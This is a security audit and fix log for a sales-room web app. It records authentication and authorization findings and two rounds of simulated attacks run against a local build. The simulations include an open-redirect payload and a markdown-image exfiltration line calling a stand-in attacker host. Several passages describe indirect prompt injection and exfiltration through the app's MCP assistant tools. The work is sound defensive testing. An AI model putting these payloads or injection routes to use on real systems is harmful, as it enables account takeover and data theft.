# Code review — 2026-12-03

Static review (code reading only, nothing exercised against a live deployment).
Baseline at review time: `tsc --noEmit` clean, 315/315 vitest passing,
`lint:design` clean. Not covered in this pass: AI/import pipeline, OAuth/MCP,
admin and upload routes.

Status legend: `[ ]` open · `[x]` fixed (see "Fix status" for the commit)

## Fix status (branch `claude/sweet-rubin-3z9aur`)

Everything below except the two open items has been fixed. Verified on each
commit with `tsc --noEmit`, vitest (354 tests by the last commit), `lint:design`
and ESLint; the last commit also passed `next build`. Migrations were
checked against an empty Postgres and against a copy built the way prod was
(`db push` drift), where the baseline is a no-op.

| Commit | Items |
|---|---|
| `47ec9c6` | 1 (unique limiter prefixes), 2 (MAP behind gates, moved to `/p/[slug]/map`), 3 (ref cookie validated against `PageContact`), 5, A5 (failure-only per-account limits), A7 (dummy bcrypt compare), A11 (page-password cookie carries a signed expiry), A13 (platform IP headers first) |
| `fb8d3a7` | Z1 (list scopes and PRIVATE access require current membership; removed member's work goes to the owner), Z5 (same-tenant check for page↔deal links), `forms/submissions` uses `accessiblePageWhere` |
| `2d96018` | Migration history: idempotent baseline for the `db push` drift |
| `260c85c` | A1 (email change needs the current password + confirmation from the new address), A2 (email verification; required for invite accept), A3 (`sessionVersion` revocation), A4/Z2/Z3 (no admin targets, 1h TTL, re-check of the impersonator, AuditLog, sensitive actions refused while impersonating), A6, A8, A9 (hashed tokens, migrated in place), A10 (refresh reuse revokes the grant), A12 (email fails closed in prod), 4 (invite accept: consent + blocked while the old workspace is on a paid plan), plus HTML escaping in all emails |
| `ef223ae` | Z4 (per-session write token for buyer writes), 6 (+ invoice subscription id moved in API 2025-03-31, so `invoice.paid` / `payment_failed` had silently stopped working), minor items, tabViews validation, `npm audit` |

Product decisions taken while fixing (revisit if wrong):
- Invite accept refuses while the user's old workspace has a live paid
  subscription, and asks for explicit consent before deleting one with content.
- A member who is removed or leaves hands their pages/deals in that team to the
  (earliest) owner.
- Email verification is not backfilled: existing users stay unverified until
  they click a link (resend in Settings or on the invite page). It is required
  only to accept an invite, not to sign in. A password reset also verifies.

Still open (superseded by round 2 below: zod 4, happy-dom 21, DOMPurify 3.5.1
with a nodeName shim, and next's postcss override are all in f59da3b):
- **zod 3 → 4** (`npm audit` high: memory exhaustion validating oversized
  constrained collections). It's a major upgrade and the MCP tool schemas use
  zod, so it needs its own change. Remaining audit entries: `next` →
  bundled postcss (build-time only; fix requires Next 16), happy-dom ≤ 20.14.6
  (SSRF/code execution via iframe/stylesheet/script loading, all of which
  `pub-html.ts` and `@tiptap/html` disable; 21.x is outside `@tiptap/html`'s
  peer range).
- **DOMPurify stays at 3.4.7.** Every release from 3.4.8 on (3.5.1 included)
  leaves `onerror` and similar attributes in place under happy-dom 20 *and*
  21: it reads `nodeName`/`attributes` through cached prototype getters that
  happy-dom doesn't serve. The `pub-html` canary catches this (all pages
  would render the fallback). 3.4.7's advisories cover `setConfig`,
  `IN_PLACE`, `SAFE_FOR_TEMPLATES`, `CUSTOM_ELEMENT_HANDLING` and Trusted
  Types, none of which we use. Re-test before every DOMPurify or happy-dom bump.
- Runtime type-checking of request bodies is done for every route touched
  here, but not repo-wide (see "Hardening" below).
- Buyer session *creation* is not gated on the page password / email gate
  (the gate cookies are scoped to `/p/`), so anyone with a page id can create
  empty sessions. Analytics noise only, rate-limited; writes into a session now
  need its token.

## Important

- [x] **1. Rate limiters share one counter in production.** `rateLimit()` defaults
  the Upstash prefix to `"rl"` (`src/lib/rate-limit.ts:127`), and the key is
  `prefix:IP:window`. 14 limiters (60s window, keyed by IP) share no prefix:
  analytics view/event, buyer session/events/heartbeat, forms submit, page
  password gate, email gate, MAP toggle, signup, forgot/reset password,
  sign-in, nextauth. Effect: the buyer tracker's own requests drain the 5/min
  form-submit budget, so an active buyer can get 429 on submit; worse behind a
  shared office IP. Invisible locally (in-memory fallback keeps one Map per
  limiter). Fix: give every limiter a unique prefix (or make `prefix` required).

- [x] **2. MAP bypasses password / email gates.** `GET /api/map/[slug]` and
  `POST /api/map/[slug]/toggle` only check `published`
  (`src/app/api/map/[slug]/route.ts:11`). Anyone with the slug can read the
  Mutual Action Plan and toggle buyer items without passing the gate.

- [x] **3. Email gate accepts any cookie value.** `src/app/p/[slug]/page.tsx:116`
  only checks that a `db_ref_<pageId>` cookie exists; it never validates the
  value against `PageContact.refToken`. `pageId` is already sent to the client
  as a gate prop. (Password gate is fine — HMAC-verified.)

- [x] **4. Accepting an invite silently deletes the user's old workspace.**
  `src/app/api/team/invite/accept/route.ts:129-143` deletes all pages and deals
  of the personal team; `accept-invite-card.tsx` shows no warning. If the old
  team has an active Stripe subscription, the `Subscription` row cascades away
  but nothing cancels it in Stripe — the user keeps being billed.
  Needs a product decision: warn, migrate pages, or block when subscribed.

## Medium

- [x] **5. Public write paths ignore publish state.**
  - `forms/submit` accepts submissions for unpublished pages and for a `formId`
    not present on the page (`src/app/api/forms/submit/route.ts:58`).
  - `pages/[id]/gate` writes a `PageContact` for pages that are unpublished or
    have no email gate (`route.ts:64`); the Contacts-book guard above it doesn't
    cover this upsert.

- [x] **6. Stripe period dates may be stored as 1970.** The webhook reads
  `sub.current_period_start/end` (`src/app/api/webhooks/stripe/route.ts:85`),
  but in the installed SDK (stripe v20.4) these live only on subscription
  items. With `?? 0`, a subscription set to cancel shows "ends Jan 1, 1970".

## Minor

- [x] 16 route handlers don't use `withErrorHandler` (billing, import, `map/*`,
  `tour`, `ai-chat`, `pages/[id]/auth`, …); `map/toggle` returns 500 on bad JSON.
- [x] `tabs/[tabId]` PUT doesn't type-check `name` / `content`.
- [x] `forms/submissions` re-implements `accessiblePageWhere` inline.
- [x] ESLint warns on hex in `pub-gate.tsx` / `pub-cover.tsx` while
  `lint:design` exempts them — the two linters' exemption lists have drifted.
- [x] `npm audit`: 28 vulnerabilities (2 critical, 10 high) — not yet triaged
  for runtime reachability.

Suggested order: 1, 2, 3 first (small, buyer-facing). 4 after the product call.

## Other

- [x] **Migration history can't build a fresh database.**
  `prisma migrate deploy` on an empty Postgres fails at
  `20260730000001_contacts_companies` with `relation "PageContact" does not
  exist` — no migration ever creates `PageContact` (it was presumably
  `db push`-ed in prod). A new environment, staging, or disaster-recovery
  rebuild via `npm run build` would fail. Fix: add a baseline migration that
  creates `PageContact` before that one (or squash/re-baseline).

---

# Security test — 2026-12-03

## SQL injection

Verdict: **no SQL injection found.**

- All DB access goes through Prisma; no other driver (`pg`, `knex`, …) in use.
- No `$queryRawUnsafe` / `$executeRawUnsafe` / `Prisma.raw` outside the
  generated client.
- All 7 raw statements use Prisma's tagged template (parameterized):
  `buyer/session/[sessionId]` (3×), `analytics/view/[viewId]`,
  `app/analytics/page.tsx`, `plan-limits.ts` advisory lock, invite-accept
  advisory lock. Verified against a local Postgres: an injection string bound
  through a tagged `$queryRaw` is treated as a value.
- No user-controlled `orderBy` or dynamic column names (the one computed key in
  `buyer/timeline` is a hardcoded field name).

### Prisma operator injection (related class)

Tested against a local Postgres (Prisma 5.22):
- `findUnique({ where: { token: { not: "" } } })` → `PrismaClientValidationError`
  (unique-field inputs must be scalars). **Safe.**
- `findFirst` / `findMany` / `updateMany` / `count` accept an operator object,
  e.g. `{ id: { not: "" } }` matches every row.

Every request-derived value that reaches a filter query was traced: each one is
either `typeof`-checked (`ai-chat` tabId, deals/rooms `pageId`), validated by
zod (MCP tools), or first goes through a `findUnique`-based ACL check
(`checkPageAccess`) that rejects objects. `map/[slug]/toggle` passes an
unchecked `itemId` to `findFirst`, but it is scoped to that page's MAP and the
following `update` by unique id rejects objects (→ 500, no data impact).

- [ ] *(partly done)* Hardening: many routes cast bodies with `as { … }` and never check types
  at runtime; non-string input surfaces as a 500 instead of a 400. Adopt zod
  (already a dependency, used by MCP) for public route bodies.
- [x] `buyer/session/[sessionId]` PATCH writes `tabViews[].tabId` / `tabName`
  without type or length checks (parameterized, so not SQLi — but unbounded
  strings from an unauthenticated endpoint).

## Authentication audit

Static review. Items marked **(verified)** were re-checked by hand after the
first pass; the rest are from the audit pass and not independently re-checked.

### High

- [x] **A1. Account takeover via email change (verified).**
  `src/app/api/account/profile/route.ts:42-67` changes the account email with
  no current password and no confirmation of the new address. Anyone holding a
  session (stolen cookie, an impersonating admin, a shared laptop) sets
  `email: attacker@x`, then uses forgot-password → the reset link goes to the
  attacker → permanent takeover, survives the original session ending.
  Fix: require `currentPassword` for email changes and switch only after the new
  address clicks a confirmation link; notify the old address.

### Medium

- [x] **A2. No email verification anywhere (verified: no `emailVerified` in
  schema).** The invite email-binding check can be satisfied by signing up as
  (or changing your email to — A1) the invitee's address before they register.
  Also allows pre-registering a victim's address.
  Fix: `emailVerified`, required at invite accept and for email changes.
- [x] **A3. Password change/reset doesn't revoke sessions.** JWT is the default
  30-day lifetime (`src/auth.ts:216`); the periodic check only confirms the user
  row exists (`auth.ts:139-154`). Stolen sessions, API keys and OAuth refresh
  tokens keep working after a reset.
  Fix: `sessionVersion`/`passwordChangedAt` checked in the `jwt` callback; on
  reset revoke OAuth tokens and offer to revoke API keys.
- [x] **A4. Impersonation is unrestricted and unaudited (target check
  verified).** `admin/impersonate/[userId]/route.ts` never checks the target's
  `isAdmin`, so admin A can act as admin B. Impersonated sessions are normal
  30-day JWTs, can change email (A1) / mint API keys / approve OAuth apps, and
  nothing is logged (no audit model).
  Fix: refuse admin targets; ~1h expiry for impersonated sessions; block
  email/password/API-key/OAuth actions when `impersonatedBy` is set; audit log.
- [x] **A5. Sign-in throttling is weak and enables lockout.** `auth.ts:10,71`:
  5/min per email counts successes too, no backoff (~7,200 guesses/account/day
  against an 8-char minimum). Anyone can keep a victim locked out by sending
  junk attempts for their email.
  Fix: count failures only, exponential backoff, per-account daily cap/CAPTCHA.
- (MAP gate bypass — same as review item 2.)

### Low

- [x] **A6. Open redirect after sign-in (verified).** `auth/signin/page.tsx:83`
  accepts `callbackUrl=/\evil.com` (starts with `/`, not `//`);
  `new URL("/\\evil.com", origin)` resolves to `https://evil.com/`, and the Next
  app router hard-navigates external URLs. Phishing: a real Dealbeam sign-in
  link that lands on an attacker page after login.
  Fix: `new URL(raw, location.origin)` and require same origin.
- [x] A7. Sign-in timing reveals registered emails (unknown email skips bcrypt,
  `auth.ts:78`); forgot-password awaits Resend only for real users. Fix: dummy
  bcrypt compare; send mail in the background. (Signup/email-change 409s leak
  existence anyway.)
- [x] A8. `account/password` current-password check has no rate limit.
- [x] A9. Password-reset and invite tokens stored in plaintext
  (`forgot-password/route.ts:41`, `team/invite/route.ts:75`). Store SHA-256, as
  API keys and OAuth already do.
- [x] A10. OAuth refresh-token reuse isn't treated as theft
  (`oauth-server.ts:239-251`). On reuse of a rotated token, revoke the whole
  user+client chain.
- [x] A11. Page-password cookie has no server-side expiry (HMAC of id+hash, no
  timestamp) and is compared with `!==`. Add expiry to the MAC;
  `timingSafeEqual`.
- [x] A12. Without `RESEND_API_KEY`, reset/invite links are written to logs
  (`lib/email.ts:14`). Fail closed in production.
- [x] A13. IP limiters trust the first `X-Forwarded-For` entry (unverified —
  safe only if the platform overwrites it; Vercel likely does).
- Info: OAuth scopes are advisory — every token carries full user permissions.

### Checked and sound

bcrypt cost 12 (pages 10); consistent email normalization; JWT `isAdmin`/
`teamId`/`plan` are UI-only, privileged checks re-read the DB; `update()`
ignores client data. Impersonation tokens: HMAC + `timingSafeEqual`, 5-min
expiry, atomic single use, minting admin re-checked. Reset tokens 256-bit, 1h,
single use in the same transaction. Account delete needs password + "DELETE".
API keys 160-bit, hashed, revocation immediate. OAuth: PKCE S256 required,
exact redirect_uri, single-use codes with replay revocation, rotating hashed
refresh tokens, constant-time client secrets, rate-limited DCR, DENY framing.
Middleware gates all app routes; `/admin` also gated in its layout. No weak
secret fallbacks.

## Authorization check

All 98 `route.ts` handlers and the MCP tools reviewed (no server actions exist).
Most handlers are correctly scoped through `checkPageAccess` /
`checkDealAccess`, parent-child ownership checks, or scope-filtered writes.

### High

- [x] **Z1. Removed team members keep access to the team's data (verified).**
  `team/members/[id]` DELETE removes only the `TeamMember` row; the rep's pages
  and deals keep the team's `teamId`. With no team, `getUserTeamId` returns null
  and every fallback becomes "rows I created/own", ignoring `teamId`:
  - `accessiblePageWhere` → `{ userId }` (`src/lib/team-auth.ts:24`); same
    inline in `api/pages/route.ts:47` and `forms/submissions/route.ts:29`.
  - `accessibleDealWhere` → `{ ownerId }` (`src/lib/deal-auth.ts:16`).
  - PRIVATE branch of `checkPageAccessFor` is creator-only with no membership
    check (`team-auth.ts:88`).
  - `buyer/analytics/[pageId]:52` and `buyer/timeline/[pageId]:47` grant on
    `page.userId === session.user.id` alone.
  - `templates` POST looks the page up by `userId` only (`:73`).

  Exploit: an owner removes a rep; with their still-valid session (30-day JWT)
  or a `dbk_` API key the rep can list every page they created in that team
  (TEAM pages included, full content), read buyer form submissions, buyer
  names/emails/engagement, their deals (values, companies), keep
  edit/publish/share/replay on their PRIVATE pages, and copy content out via
  templates. MCP `list_pages` / `list_deals` inherit this via the same helpers.
  Same leak applies to PRIVATE pages when the user later joins another team.

  Fix: no-team fallbacks `{ userId, teamId: null }` / `{ ownerId, teamId: null }`;
  PRIVATE branch also requires membership when `page.teamId` is set; replace the
  inline checks in buyer analytics/timeline with `checkPageAccess(id, "view")`;
  decide what member removal does with the rep's pages/deals (reassign to owner).

### Medium

- [x] Z2. Admin can impersonate another admin — same as A4 (verified).
- [x] Z3. `impersonatedBy` is never read by any route, so impersonated
  sessions can mint API keys, approve OAuth apps and change the email (A1) —
  durable access that outlives the impersonation and the admin's demotion. The
  jwt callback never re-checks the impersonator. See A4 for the fix.

### Low

- [x] Z4. Public buyer writes (`buyer/session/[sessionId]` PATCH, `buyer/events`,
  `buyer/session/[sessionId]/recording`) accept any session id, don't re-check
  `published`, and recording's "larger chunk wins" lets anyone with a session id
  overwrite a real replay chunk with forged rrweb events. Ids are cuid (not
  sequential, but not secret). Fix: per-session HMAC write token issued at
  session start, required on every write.
- [x] Z5. Deal↔room linking (`deals/[id]/rooms`, `deals` POST with `pageId`, MCP
  `create_deal` / `link_page`, `create_page` with `dealId`) never checks
  `page.teamId === deal.teamId` — only reachable with multiple memberships,
  which invite-accept mostly prevents (unverified reachability).

### Checked and correctly scoped

Pages, tabs, reorder, contacts, cover/logo, duplicate, lock, share, MAP and
items (child-in-parent checks); deals, comments, stakeholders, rooms (child in
deal; owner reassignment limited); companies/contacts/stages (scope-filtered,
reorder must be an exact permutation); team/brand/invites/members/billing
(OWNER-gated, same-team); synced blocks (team-scoped, also at render);
templates GET / from-template; import + AI chat (tab writes filtered by
`pageId`); recordings GET and `analytics/[pageId]` (`checkPageAccess`); account
routes (user-scoped); OAuth authorize/token/revoke (client-bound); admin routes
(`requireAdmin` re-reads DB); Stripe webhook (signature); MCP tools (bound to
principal, `*For` ACL — except Z1 inherited via list helpers).

---

## Security summary

| Area | Result |
|---|---|
| SQL injection | None found; raw SQL all parameterized; Prisma operator injection not exploitable on traced paths |
| Authentication | 1 High (A1 email-change takeover), 4 Medium, 8 Low |
| Authorization | 1 High (Z1 removed-member access), 2 Medium (impersonation), 2 Low |

Suggested fix order: Z1, A1, review items 2–3 (gate bypasses), A4/Z3
(impersonation), A2/A3, then the rest.

---

## Round 2: AI-generated-code threat review and compliance controls

Checked against the failure classes that 2026 research on AI-assisted ("vibe
coded") applications reports most often: missing authorization / IDOR, SSRF,
XSS and CSS injection, indirect prompt injection and markdown/image
exfiltration, MCP tool abuse and OAuth scope gaps, mass assignment, leaked
secrets, missing security headers, denial of wallet, vulnerable or
hallucinated dependencies. Sources: Cloud Security Alliance Labs (vibe-coding
CVE surge, MCP security, indirect prompt injection in the wild), vibe-eval.com
monthly reports (Aug, Nov 2026), Vibe Security Radar, OWASP GenAI LLM01:2026,
NSA MCP security CSI, the July 2026 Next.js advisories (fixed in 15.5.21;
we run 15.5.29), arXiv 2608.00150 and 2608.20963.

| # | Finding | Fix | Commit |
|---|---|---|---|
| R1 | `PUT /api/pages/[id]` accepted arbitrary slug/links/tags/media URLs (mass assignment, `javascript:` links, off-site images) | `validatePageUpdate` (`lib/page-update-input.ts`) | df10d6e |
| R2 | Uploads trusted the declared MIME type | Magic-byte sniffing (`lib/image-sniff.ts`) on all four upload routes | df10d6e |
| R3 | Page-view duration PATCH writable by anyone holding a view id | Scoped HMAC write token | df10d6e |
| R4 | Email gate: typing a shared contact's address handed out their ref token and let the visitor rename them | Gate pass cookie only; `PageContact.selfRegistered` | df10d6e |
| R5 | Form synced-block fallback not scoped to the page/team | Scoped to embedded blocks of the page's team | df10d6e |
| R6 | textStyle `color` reached inline CSS unfiltered (overlay + data exfiltration via `background-image`) | `lib/safe-css.ts` on render and in AI output | df10d6e |
| R7 | AI/import output: unsafe hrefs, arbitrary media URLs, any node type; prompt data unframed | `sanitizeDoc` media allowlist, safe hrefs, standard nodes for imports, `asPromptData` | df10d6e |
| R8 | Raw model output / SDK errors echoed to users | Generic messages, details logged | df10d6e |
| R9 | MCP returned visitor-written text unlabelled (indirect prompt injection) | `lib/untrusted.ts`, `notice` field, server instructions | bc987ea |
| R10 | MCP `share_page` could email any address in one call (exfiltration) | Preview + HMAC confirm token for new recipients; 200 emails/user/day | bc987ea |
| R11 | OAuth `read` scope advisory only | Read-only grants get only `readOnlyHint` tools | bc987ea |
| R12 | MCP tool errors leaked Prisma messages; AI/upload limits keyed per user+IP | Generic tool errors; per-user keys; per-IP pre-auth MCP limit | bc987ea |
| R13 | Production advisories: DOMPurify, happy-dom (host code execution), zod, postcss | Upgraded; nodeName shim keeps DOMPurify sanitizing under happy-dom | f59da3b |

### Final review of the round (independent pass)

| # | Finding | Fix |
|---|---|---|
| F1 | Table `colwidth` strings concatenated into `style="width:…px"`: CSS injection on published pages, also via AI/import (bypassed `standardNodesOnly` and the media allowlist); huge `colspan` looped the renderer | `safeColwidth` / `safeTableCellAttrs` (`lib/safe-css.ts`) on render (`pub-html.ts` `cleanNode`, `pub-nodes.ts`) and in `sanitizeDoc` |
| F2 | MCP `share_page` confirmation bypass: add a contact without `sendEmail`, then email it as "already shared" | Confirmation for every email; `page.shared_by_assistant` audit; limitation (token returns to the model) documented in `docs/MCP.md` |
| F3 | One admin could reset another admin's MFA + password and sign in as them | Admin console refuses MFA/password resets on admin accounts (and on oneself); the user is emailed on either reset |
| F4 | Page PUT validation rejected scheme-less link URLs, long titles/labels/tags; one bad field dropped the editor's whole keepalive save | `normalizePageUpdate` (prefix `https://`, trim to limits); unchanged stored links pass; input `maxLength`; tag save checks `res.ok` |
| F5 | Share-email daily cap was check-then-act | Per-email atomic `limit()`; sending stops once spent; `emailed` per recipient |
| F6 | Image-host allowlist accepted every Vercel customer's Blob store | Pinned to our store id from `BLOB_READ_WRITE_TOKEN` (`blobStoreHost`); OG image uses the same check |
| F7 | Rotating `AUTH_SECRET` broke every authenticator | Previous-key fallback with lazy re-seal (`secretBoxKeys`, `openSecretRotating`) |
| F8 | Code just used to enrol is refused at the next sign-in (replay protection) | Kept; UI tells the user to wait for the next code |
| F9 | Pre-migration gate sign-ups default to `selfRegistered = false` | Accepted: no reliable marker in old rows; MCP no longer relies on it (F2) |
| F10 | `auditSession` took `teamId` from the JWT (stale after a team move) | Current team read from the DB |

Compliance controls added (2535bd9): TOTP MFA (required for admins), full
audit trail with admin/team views, retention cron, password and session
policies, security CI (npm audit, gitleaks, CodeQL, Dependabot). The
documentation set is in `docs/compliance/`.

## Attack simulation (2026-12-03)

Ten non-destructive attack scenarios were run against a local production
build (`next build` + `next start`, `NODE_ENV=production`) on a throwaway
database with fake tenants: victim "Alice" (published confidential page,
deal, shared buyer contact), attacker "Bob" (separate tenant) and an admin.
No live system was touched. Upstash was not configured, so the in-memory
limiter stood in for it, and rotating client IPs were simulated with
`x-forwarded-for`. On Vercel the platform-set `x-vercel-forwarded-for` takes
precedence.

| # | Attack | Result |
|---|---|---|
| A1 | Cross-tenant IDOR: 12 read/write/delete probes on the victim's page, tab, contacts, analytics, buyer timeline and deal, plus list endpoints | Blocked (all 403/404; nothing leaked or changed) |
| A2 | Mass assignment: page `userId`/`teamId`/`id`/`slug`, profile `isAdmin`/`email` | Blocked (400; email change needs the current password; admin API 403) |
| A3 | Stored XSS / CSS injection / render DoS on a published page: script text, `javascript:` link and CTA, `onerror` image, unknown `rawHtml` node, textStyle and `colwidth` CSS, `colspan: 1e9`, arbitrary embed | **Found:** the embed block framed any https host (`<iframe src="https://evil…">`). CSP `frame-src` stops it in the browser, but nothing stopped it server-side. **Fixed:** iframes are rendered only for the CSP hosts (`FRAMEABLE_HOSTS`, test pins it to `next.config.mjs`); anything else becomes a plain link. The rest was blocked; the page rendered in under 50 ms |
| A4a | Password brute force: 25 attempts from 25 IPs, 6 from one IP | Blocked (per-account budget of 20/h and 50/d, plus 5 per 15 min per account+IP). Trade-off: the correct password is also refused until the window passes; the forgot-password email still works |
| A4b | MFA: admin console without MFA, sign-in without a code, setup-code replay, 6 guesses, valid-code replay | Blocked (admin 403 until enrolled; replays and guesses refused; a valid code works) |
| A5 | Analytics forgery: PATCH another view's duration without or with a forged token; events on an invented buyer session | Blocked (404) |
| A6 | Email gate: type a shared buyer's address to get their tracking ref token / rename them | Blocked (token not exposed; contact unchanged) |
| A7 | Uploads: HTML declared `image/png`, SVG with `onload`, `text/html`, upload to another tenant's page, PNG magic bytes followed by HTML | Blocked (400/403). The PNG-magic file is accepted as `image/png` and stored with that content type on the separate Blob origin, so it isn't executable |
| A8 | MCP with the attacker's own API key: tools on the victim's page; email exfiltration via a contact added earlier without `sendEmail`; reusing a confirm token for another address; no or fake credentials | Blocked (cross-tenant refused; every send needs confirmation; a token bound to other recipients is refused; 401) |
| A9 | Admin APIs, impersonation and audit log as a normal user; cron without or with a wrong secret; `/admin` page; open redirect via `callbackUrl` (absolute, `//`, `/\`, `javascript:`); admin resetting own MFA from the console | Blocked (403, 401, streamed redirect to `/` with no admin data, no off-site redirect, 400) |
| A10 | Headers and fingerprinting | **Found:** `X-Powered-By: Next.js`. **Fixed:** `poweredByHeader: false`. CSP, HSTS, X-Frame-Options, nosniff and Referrer-Policy are present; `/.env` and `/.git/config` are not served. Still open: `script-src 'unsafe-inline'` |

CodeQL on the PR flagged three items:
- **Modulo bias in recovery-code generation** (31-letter alphabet). Fixed: `crypto.randomInt`.
- **`page-gate.ts` and `mcp/share-confirm.ts` "password hash with insufficient effort"**: false positives. Both are HMAC-SHA256 signatures over a bcrypt hash or a user id, not password storage. They should be dismissed as such in GitHub code scanning.

## Attack simulation, round 2: 2026 vibe-code attack patterns (2026-12-03)

Research first (public write-ups from Q3–Q4 2026 on attacks against
AI-built apps and MCP servers), then ten scenarios built from it, run the
same way as round 1: local production build, throwaway database, fake
tenants, nothing live touched.

Patterns researched: one-click account takeover through MCP OAuth dynamic
client registration (most MCP servers accept any client name and redirect);
data exfiltration through markdown images in assistant output (a hidden
instruction makes the model emit `![](https://attacker/?d=…)`, which the
chat client fetches); the October/November 2026 Next.js advisories (image
optimizer, cache poisoning, middleware/header tricks); secrets and source
maps in client bundles; race conditions on limits and single-use tokens;
credentials that survive a password reset; JWT sessions that survive
sign-out; account enumeration; webhook and cron forgery.

| # | Attack | Result |
|---|---|---|
| B1 | OAuth consent phishing: register a client called "Claude" with an attacker redirect, send the victim the consent link | **Found:** the screen showed the redirect host but had no "unverified app" warning and used the self-declared name. **Fixed:** registration refuses Claude / Anthropic / ChatGPT / OpenAI / Dealbeam names unless every redirect is on that vendor's host or a local app (`impersonatesKnownApp`); the consent screen names the app after its redirect host (`presentClient`: claude.ai, chatgpt.com are "Verified"), and any other web host gets a warning. Code replay, `plain` PKCE and unregistered redirects were already refused |
| B2 | Persistence: mint an API key from a stolen session, survive the owner's password change | **Found:** the key kept working (password reset revoked OAuth but not keys; password change revoked neither). **Fixed:** password change, reset and admin reset revoke every API key and OAuth grant (`lib/credential-revocation.ts`); a new API key emails the owner |
| B3 | Next.js header tricks: `x-middleware-subrequest`, RSC prefetch, image-optimizer SSRF, `x-forwarded-host` on redirects | **Found:** the `?ref=` redirect built its Location from `x-forwarded-host`, with no cache header (open redirect / cache poisoning when not behind Vercel). **Fixed:** middleware reads that header only on Vercel (where the edge overwrites it) and marks redirects `no-store`. The rest was blocked |
| B4 | Secrets and source maps in `.next/static` | Blocked (no server env values, no `.map` files) |
| B5 | Races: 12 parallel page / deal creates on FREE, one recovery code ×8, one `share_page` confirm token ×5 | **Found:** the confirm token was reusable (two sends). **Fixed:** the token is spent on first use (`lib/single-use.ts`, the nonce table), so a replay or race sends nothing. Plan caps and recovery codes held |
| B6 | Render DoS: 60 000-deep nested document, 30 MB body | Blocked (rendered in 56 ms; 400) |
| B7 | Markdown-image exfiltration through visitor text (CTA label, link text, gate name) reaching `get_recent_activity` / `list_contacts` | **Found:** markdown images, links and raw `<img>` reached the assistant intact; also, a buyer session could be started on an email-gated page without passing the gate. **Fixed:** `untrustedText` defangs markup (`![` → `[`, `](` / `][` / `]:` broken, `<>` removed) and `list_contacts` / `list_companies` use it; `POST /api/buyer/session` requires the page's gates (`passesBuyerGates`) |
| B8 | Account enumeration: signup, forgot password, sign-in timing | **Found:** signup answered 409 "already exists". **Fixed:** signup answers `201 {ok:true}` either way (hash computed on both paths) and emails the existing owner (one per hour). Residual: the client's automatic sign-in after signup only succeeds for a new account, an oracle limited by the signup limiter (3/min per IP). Forgot password and sign-in timing were already uniform |
| B9 | Sessions: forged and `alg:none` JWTs, stolen cookie after the victim signs out, cross-site `text/plain` POST, CORS | **Found:** a copied cookie stayed valid after sign-out. **Fixed:** each sign-in gets a session id (`sid`); sign-out records it (Auth.js `events.signOut`) and the 5-minute recheck refuses it, so a copied cookie dies within `SESSION_RECHECK_MS`. The rest was blocked |
| B10 | Stripe webhook unsigned / wrong secret / replayed, cron near-miss secret or secret in query, API key in query or cookie, revoked key | Blocked (400 / 401) |

All fixes were re-run against a fresh build with the same scripts and came
back blocked. Pinned by `src/lib/__tests__/vibe-attacks-round2.test.ts`,
`untrusted.test.ts` and the replay case in `mcp-server.test.ts`.
